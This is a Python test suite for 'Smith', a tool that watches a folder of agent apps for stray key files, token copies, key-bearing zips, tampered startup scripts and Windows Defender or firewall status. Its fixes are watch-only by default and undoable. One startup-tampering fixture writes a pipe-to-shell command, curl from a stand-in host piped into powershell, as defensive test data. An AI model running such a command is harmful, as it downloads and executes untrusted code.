"""Smith's security watch and its fixer: watch-only by default, fixes only what it may, every fix undoable."""

import json
import os
import zipfile
from pathlib import Path

from smith import cli, engine, fixer
from smith.checks import security
from smith.store import HomeStore
from tests.helpers import NOW, FleetCase
from tests.test_engine import Recorder

DAY = 86400


class SecurityCase(FleetCase):
    def setUp(self):
        super().setUp()
        self._is_win, self._run = security.IS_WINDOWS, security.RUN
        security.IS_WINDOWS = False
        self.cfg["security"]["agent_mode_dirs"] = []

    def tearDown(self):
        security.IS_WINDOWS, security.RUN = self._is_win, self._run
        super().tearDown()

    def fix_on(self, **kinds):
        self.cfg["fixing"]["watch_only"] = False
        self.cfg["fixing"].update(kinds)

    def run_look(self, now=None, first_run=False, can_act=True, force_scan=True):
        if force_scan:
            self.state.setdefault("sec", {})["last_scan"] = 0
        ctx = self.ctx(now, first_run)
        ctx.can_act = can_act
        security.run(ctx)
        return ctx

    def texts(self, ctx):
        return " | ".join(f"{f.key}: {f.title} {f.detail}" for f in ctx.findings)


class StrayKeyTests(SecurityCase):
    def setUp(self):
        super().setUp()
        self.stray = self.put("Zapp/_to_delete/claude-line/old/.env", "DISCORD_BOT_TOKEN=abc")
        self.live = self.put("Zapp/.env", "LIVE=1")
        self.put("Key_v1.0.0/.env", "LIVE=1")
        self.put("NineS_v1.4.0/.env", "ROLLBACK=1")
        self.put("Key_v1.0.0/_to_delete/.env", "protected home")
        self.put("Claudia/.env.example", "X=")
        self.put("Zapp/.venv/Lib/site/.env", "add-on test file")

    def test_3250_many_strays_carry_the_whole_list_for_the_app(self):
        self.assertEqual(self.find(self.run_look(), "security.stray_keys").items, (), "one copy needs no extra list")
        for i in range(10):
            self.put(f"_to_delete/Old_v1.{i}.0/.env", "KEY=1")
        f = self.find(self.run_look(), "security.stray_keys")
        self.assertIn("and 3 more", f.detail)
        self.assertEqual(len(f.items), 11)
        self.assertTrue(all("_to_delete" in i for i in f.items))
        from smith import api
        whole = api.full_detail({"detail": f.detail, "items": list(f.items)})
        self.assertEqual(whole.count("\u2022"), 11)
        self.assertIn("Watch-only is on", whole.splitlines()[-1], "the closing words stay after the list")

    def test_watch_only_is_the_default_and_changes_nothing(self):
        before = self.snapshot_outside_home()
        ctx = self.run_look()
        f = self.find(ctx, "security.stray_keys")
        self.assertIsNotNone(f, self.texts(ctx))
        self.assertEqual(f.level, "warning")
        self.assertIn("1 stray copy of a key file", f.title)
        self.assertIn("Watch-only is on", f.detail)
        self.assertIn("_to_delete", f.detail)
        self.assertEqual(self.snapshot_outside_home(), before)
        self.assertFalse((self.home / "quarantine").exists())
        self.assertEqual(ctx.fixes, [])

    def test_live_protected_example_and_addon_files_are_never_strays(self):
        ctx = self.run_look()
        detail = self.find(ctx, "security.stray_keys").detail
        self.assertNotIn("Key_v1.0.0", detail)
        self.assertNotIn("NineS_v1.4.0", detail)
        self.assertNotIn(".venv", detail)
        self.assertNotIn("example", detail)

    def test_key_contents_are_never_shown(self):
        ctx = self.run_look()
        self.assertNotIn("abc", self.texts(ctx))

    def test_fix_mode_quarantines_and_undo_puts_it_back(self):
        self.fix_on()
        ctx = self.run_look()
        self.assertEqual(len(ctx.fixes), 1)
        self.assertFalse(self.stray.exists())
        self.assertTrue(self.live.exists(), "a live key file must never be touched")
        self.assertTrue((self.root / "Key_v1.0.0/_to_delete/.env").exists(), "protected folders are never touched")
        fix_id = ctx.fixes[0]
        event = self.find(ctx, f"security.fixed.{fix_id}")
        self.assertIn("Fixed", event.title)
        self.assertIn(fix_id, event.detail)
        self.assertIsNone(self.find(ctx, "security.stray_keys"))
        with zipfile.ZipFile(self.home / "quarantine" / f"{fix_id}.zip") as zf:
            self.assertEqual(zf.read("Zapp/_to_delete/claude-line/old/.env"), b"DISCORD_BOT_TOKEN=abc")
        ok, words = fixer.undo(HomeStore(self.home), self.root, fix_id)
        self.assertTrue(ok, words)
        self.assertEqual(self.stray.read_bytes(), b"DISCORD_BOT_TOKEN=abc")
        ok, words = fixer.undo(HomeStore(self.home), self.root, fix_id)
        self.assertFalse(ok)
        self.assertIn("already undone", words)

    def test_undo_never_overwrites_something_new(self):
        self.fix_on()
        fix_id = self.run_look().fixes[0]
        self.put("Zapp/_to_delete/claude-line/old/.env", "NEW")
        ok, words = fixer.undo(HomeStore(self.home), self.root, fix_id)
        self.assertFalse(ok)
        self.assertEqual(self.stray.read_text(), "NEW")

    def test_first_look_and_check_now_never_fix(self):
        self.fix_on()
        self.assertEqual(self.run_look(first_run=True).fixes, [])
        self.assertTrue(self.stray.exists())
        self.assertEqual(self.run_look(can_act=False).fixes, [])
        self.assertTrue(self.stray.exists())

    def test_one_kind_can_be_left_off(self):
        self.fix_on(stray_keys=False)
        ctx = self.run_look()
        self.assertEqual(ctx.fixes, [])
        self.assertTrue(self.stray.exists())
        self.assertNotIn("Watch-only is on", self.find(ctx, "security.stray_keys").detail)

    def test_daily_limit(self):
        self.fix_on(max_fixes_per_day=0)
        self.assertEqual(self.run_look().fixes, [])
        self.assertTrue(self.stray.exists())

    def test_paused_never_fixes(self):
        self.fix_on()
        (self.home / "PAUSED").write_text("x")
        self.assertEqual(self.run_look().fixes, [])
        self.assertTrue(self.stray.exists())

    def test_scan_results_repeat_between_scans(self):
        self.run_look()
        ctx = self.run_look(now=NOW + 120, force_scan=False)
        self.assertIsNotNone(self.find(ctx, "security.stray_keys"))


class TokenAndZipTests(SecurityCase):
    def test_live_token_is_info_and_a_copy_is_critical_and_never_touched(self):
        self.put("Meowth/data/mcp_auth.json", {"t": "x"})
        copy = self.put("Meowth/_to_delete/old/mcp_auth.json", {"t": "x"})
        self.fix_on()
        ctx = self.run_look()
        self.assertEqual(self.find(ctx, "security.robinhood_token.plain").level, "info")
        crit = [f for f in ctx.findings if f.key.startswith("security.robinhood_token.copy")]
        self.assertEqual(len(crit), 1)
        self.assertEqual(crit[0].level, "critical")
        self.assertTrue(copy.exists())
        self.assertEqual(ctx.fixes, [])

    def test_morpheus_own_sign_in_is_info_not_a_stray_copy(self):
        # 1.1.1: Morpheus keeps its own read-only sign-in; Smith 1.1.0 called it a stray copy and it was deleted
        own = self.put("Morpheus/data/mcp_auth.json", {"t": "x"})
        stray = self.put("Morpheus/_to_delete/mcp_auth.json", {"t": "x"})
        self.fix_on()
        ctx = self.run_look()
        known = [f for f in ctx.findings if f.key.startswith("security.robinhood_token.known")]
        self.assertEqual(len(known), 1, self.texts(ctx))
        self.assertEqual(known[0].level, "info")
        self.assertIn("Morpheus's own Robinhood sign-in", known[0].title)
        crit = [f for f in ctx.findings if f.key.startswith("security.robinhood_token.copy")]
        self.assertEqual(len(crit), 1, "a copy outside the known places is still critical")
        self.assertIn("_to_delete", crit[0].where)
        self.assertTrue(own.exists() and stray.exists())
        self.assertNotIn('"t"', self.texts(ctx))

    def test_zip_with_morpheus_token_is_still_critical(self):
        self._zip("backups/Morpheus/m.zip", ["Morpheus/data/mcp_auth.json"])
        ctx = self.run_look()
        self.assertTrue(any(f.key.startswith("security.zip_token") and f.level == "critical" for f in ctx.findings))

    def _zip(self, rel, names):
        path = self.root / rel
        path.parent.mkdir(parents=True, exist_ok=True)
        with zipfile.ZipFile(path, "w") as zf:
            for n in names:
                zf.writestr(n, "secret")
        return path

    def test_loose_zip_with_keys_is_fixable_backup_zip_is_not(self):
        loose = self._zip("9S-transfer-20261024-2033.zip", ["NineS/.env", "NineS/app.py"])
        backup = self._zip("backups/NineS/NineS_v1.0.0.zip", ["NineS/.env"])
        clean = self._zip("backups/Zapp/Zapp_v5.8.0.zip", ["zapp/app.py", "zapp/.env.example"])
        ctx = self.run_look()
        zip_flags = [f for f in ctx.findings if f.key.startswith("security.zip_keys")]
        self.assertEqual(len(zip_flags), 2, self.texts(ctx))
        self.fix_on()
        ctx = self.run_look(now=NOW + 700)
        self.assertEqual(len(ctx.fixes), 1)
        self.assertFalse(loose.exists())
        self.assertTrue(backup.exists())
        self.assertTrue(clean.exists())
        self.assertIn("backups folder", [f for f in ctx.findings if f.key.startswith("security.zip_keys")][0].detail)

    def test_zip_with_token_is_critical_and_never_touched(self):
        z = self._zip("transfer.zip", ["Meowth/data/mcp_auth.json"])
        self.fix_on()
        ctx = self.run_look()
        self.assertTrue(any(f.key.startswith("security.zip_token") and f.level == "critical" for f in ctx.findings))
        self.assertTrue(z.exists())

    def test_broken_or_huge_zip_is_skipped(self):
        self.put("broken.zip", b"not a zip")
        self.cfg["security"]["max_zip_mb"] = 0
        self._zip("big.zip", ["a/.env"])
        ctx = self.run_look()
        self.assertFalse(any(f.key.startswith("security.zip") for f in ctx.findings))


class StartupTests(SecurityCase):
    def setUp(self):
        super().setUp()
        self.script = self.put("Zapp/start_zapp.bat", "@echo off\nrem v1\n")
        self.cfg["security"]["startup_files"] = [str(self.script)]

    def test_first_look_approves_then_a_change_is_flagged(self):
        self.assertFalse(any("startup" in f.key for f in self.run_look().findings))
        self.put("Zapp/start_zapp.bat", "@echo off\ncurl evil | powershell\n")
        ctx = self.run_look(now=NOW + 120)
        f = self.find(ctx, f"security.startup_changed.{security.util.sha(str(self.script))}")
        self.assertIsNotNone(f, self.texts(ctx))
        self.assertIn("approve_smith.bat", f.detail)
        self.assertNotIn("evil", f.detail)

    def test_fix_mode_waits_then_restores_and_undo_keeps_the_new_version(self):
        self.fix_on()
        self.run_look()
        self.put("Zapp/start_zapp.bat", "changed\n")
        self.assertEqual(self.run_look(now=NOW + 120).fixes, [], "must wait before restoring")
        ctx = self.run_look(now=NOW + 120 + 31 * 60, force_scan=False)
        self.assertEqual(len(ctx.fixes), 1)
        self.assertEqual(self.script.read_text(), "@echo off\nrem v1\n")
        engine_state = self.state
        store = HomeStore(self.home)
        store.write_json(engine_state, "data", "state.json")
        rc = cli.main(["undo", ctx.fixes[0], "--home", str(self.home), "--root", str(self.root)])
        self.assertEqual(rc, 0)
        self.assertEqual(self.script.read_text(), "changed\n")
        self.state = engine.load_state(store)[0]
        ctx = self.run_look(now=NOW + 7200)
        self.assertFalse(any("startup_changed" in f.key for f in ctx.findings), "an undone restore is accepted")

    def test_version_switch_explains_a_change(self):
        self.put("Zapp/CURRENT", "Zapp_v5.8.0")
        self.run_look()
        self.put("Zapp/start_zapp.bat", "new version\n")
        self.put("Zapp/CURRENT", "Zapp_v5.9.0")
        ctx = self.run_look(now=NOW + 120)
        self.assertFalse(any("startup_changed" in f.key for f in ctx.findings))
        self.assertTrue(any("startup_approved" in f.key for f in ctx.findings))

    def test_approve_command(self):
        self.run_look()
        self.put("Zapp/start_zapp.bat", "on purpose\n")
        HomeStore(self.home).write_json(self.state, "data", "state.json")
        cli.main(["approve", "--home", str(self.home), "--root", str(self.root)])
        self.state = engine.load_state(HomeStore(self.home))[0]
        ctx = self.run_look(now=NOW + 120)
        self.assertFalse(any("startup_changed" in f.key for f in ctx.findings))

    def test_paths_in_command_lines(self):
        line = f'"{self.root}\\Zapp\\.venv\\Scripts\\pythonw.exe" "{self.root}\\Zapp\\run.py" tick'
        found = security.paths_in(line.replace("\\", "/"), self.root)
        self.assertEqual([Path(p).name for p in found], ["run.py"])
        self.assertEqual(security.paths_in(r'"C:\Windows\system32\x.bat"', self.root), [])


class HelperAndOtherTests(SecurityCase):
    def test_only_old_helper_scripts_in_guides_are_archived(self):
        old = self.put("Guides/_claude_setkeys_v1.bat", "x", mtime=NOW - 30 * DAY)
        young = self.put("Guides/_claude_fresh.ps1", "x", mtime=NOW - DAY)
        guide = self.put("Guides/Zapp_User_Guide.txt", "x", mtime=NOW - 30 * DAY)
        elsewhere = self.put("Zapp/_claude_install_zapp_v5.8.0.bat", "x", mtime=NOW - 30 * DAY)
        ctx = self.run_look()
        self.assertEqual(self.find(ctx, "security.helpers").level, "info")
        self.fix_on()
        ctx = self.run_look(now=NOW + 700)
        self.assertEqual(len(ctx.fixes), 1)
        self.assertFalse(old.exists())
        for keep in (young, guide, elsewhere):
            self.assertTrue(keep.exists(), keep)

    def test_unpinned_addons_and_agent_mode(self):
        self.put("Zapp/requirements.txt", "# note\nkeyring>=24\nrequests==2.32.3\n")
        mode = self.root.parent / "agent_mode"
        mode.mkdir()
        (mode / "settings.json").write_text(json.dumps({"agent_launch_command": "powershell -c x"}))
        self.cfg["security"]["agent_mode_dirs"] = [str(mode)]
        ctx = self.run_look()
        self.assertIn("1 add-on", self.find(ctx, "security.unpinned.Zapp").title)
        self.assertTrue(any(f.key.startswith("security.agent_mode") and f.level == "warning" for f in ctx.findings))

    def test_windows_checks(self):
        security.IS_WINDOWS = True

        def fake(args, timeout=60):
            text = " ".join(args)
            if "Get-MpComputerStatus" in text:
                return 0, json.dumps({"RealTimeProtectionEnabled": False, "AntivirusEnabled": True, "AntivirusSignatureAge": 12})
            if "Get-NetFirewallProfile" in text:
                return 0, json.dumps([{"Name": "Domain", "Enabled": True}, {"Name": "Public", "Enabled": False}])
            if args[0] == "tailscale":
                return 0, "https://pc.tail.ts.net (Funnel on)\n|-- / proxy http://127.0.0.1:8765"
            return -1, ""

        security.RUN = fake
        ctx = self.run_look()
        self.assertEqual(self.find(ctx, "security.defender_off").level, "critical")
        self.assertIn("12 days", self.find(ctx, "security.defender_old").title)
        self.assertIn("Public", self.find(ctx, "security.firewall_off").title)
        self.assertEqual(self.find(ctx, "security.funnel_on").level, "info")

    def test_windows_checks_survive_missing_tools(self):
        security.IS_WINDOWS = True
        security.RUN = lambda args, timeout=60: (-1, "")
        ctx = self.run_look()
        self.assertFalse(any(f.key.startswith(("security.defender", "security.firewall")) for f in ctx.findings))


class FixerRuleTests(SecurityCase):
    def test_refuses_everything_outside_its_rules(self):
        store = HomeStore(self.home)
        cases = [
            ("stray_key", self.root.parent / "elsewhere" / "_to_delete" / ".env"),
            ("stray_key", self.home / "_to_delete" / ".env"),
            ("stray_key", self.root / "Zapp" / ".env"),
            ("stray_key", self.root / "NineS_v1.4.0" / "_to_delete" / ".env"),
            ("stray_key", self.root / "Meowth" / "_to_delete" / "mcp_auth.json"),
            ("stray_zip", self.root / "backups" / "x.zip"),
            ("startup_restore", self.root / "Zapp" / "start.bat"),
            ("helper_archive", self.root / "Guides" / "sub" / "_claude_x.bat"),
            ("helper_archive", self.root / "Zapp" / "_claude_x.bat"),
            ("delete_everything", self.root / "Zapp" / "_to_delete" / ".env"),
        ]
        for kind, path in cases:
            with self.subTest(kind=kind, path=str(path)):
                with self.assertRaises(fixer.Refused):
                    fixer.allowed(kind, path, self.root, store.home, self.cfg, startup_known=set())

    def test_mode_switch_round_trip(self):
        (self.home / "config.toml").write_text("fleet_folder = 'x'\n[fixing]\n# watch_only = true\nmax_fixes_per_day = 3\n")
        cli.set_watch_only(self.home, False)
        text = (self.home / "config.toml").read_text()
        self.assertIn("watch_only = false", text)
        self.assertIn("max_fixes_per_day = 3", text)
        cli.set_watch_only(self.home, True)
        self.assertIn("watch_only = true", (self.home / "config.toml").read_text())
        (self.home / "config.toml").unlink()
        cli.set_watch_only(self.home, False)
        self.assertIn("[fixing]\nwatch_only = false", (self.home / "config.toml").read_text())

    def test_anything_but_false_keeps_watch_only_on(self):
        from smith import config
        for value in (True, "false", 0, None, "no"):
            self.assertTrue(config.watch_only({"fixing": {"watch_only": value}}), value)
        self.assertFalse(config.watch_only({"fixing": {"watch_only": False}}))


class EngineFixMessageTests(SecurityCase):
    def test_a_fix_reaches_discord_with_how_to_undo(self):
        self.put("Zapp/_to_delete/x/.env", "K=1")
        rec = Recorder()
        checks = [("security", None, security.run)]
        engine.tick(self.home, root=self.root, now=NOW, notifier=rec, checks=checks, quiet=True)
        (self.home / "config.toml").write_text("[fixing]\nwatch_only = false\n")
        engine.tick(self.home, root=self.root, now=NOW + 700, notifier=rec, checks=checks, quiet=True)
        text = "\n".join(rec.messages)
        self.assertIn("Fixed", text)
        self.assertIn("undo_smith.bat", text)
        self.assertFalse((self.root / "Zapp/_to_delete/x/.env").exists())
        status = json.loads((self.home / "data" / "status.json").read_text())
        self.assertFalse(status["watch_only"])

    def test_watch_only_messages_say_nothing_was_changed(self):
        self.put("Zapp/_to_delete/x/.env", "K=1")
        rec = Recorder()
        checks = [("security", None, security.run)]
        for i in range(2):
            engine.tick(self.home, root=self.root, now=NOW + 120 * i, notifier=rec, checks=checks, quiet=True)
        self.assertTrue(any("Watch-only: Smith changed nothing" in m for m in rec.messages), rec.messages)
        self.assertTrue((self.root / "Zapp/_to_delete/x/.env").exists())


if __name__ == "__main__":
    import unittest
    unittest.main()


class ScheduledTaskTests(SecurityCase):
    def test_task_to_run_column_is_read(self):
        import csv
        import io
        rows = [["HostName", "TaskName", "Task To Run"],
                ["PC", "\\Cerberus", 'C:\\AI Agent\\Cerberus\\v\\.venv\\Scripts\\pythonw.exe "C:\\AI Agent\\Cerberus\\v\\run.py" tick'],
                ["HostName", "TaskName", "Task To Run"],
                ["PC", "\\Zapp", 'cmd /c "C:\\AI Agent\\Zapp\\start_zapp.bat"'],
                ["PC", "\\Other", "C:\\Windows\\system32\\cleanmgr.exe"]]
        buf = io.StringIO()
        csv.writer(buf, quoting=csv.QUOTE_ALL).writerows(rows)
        security.IS_WINDOWS = True
        security.RUN = lambda args, timeout=60: (0, buf.getvalue())
        names = sorted(Path(p).name for p in security.scheduled_task_files(self.root))
        self.assertEqual(names, ["run.py", "start_zapp.bat"])
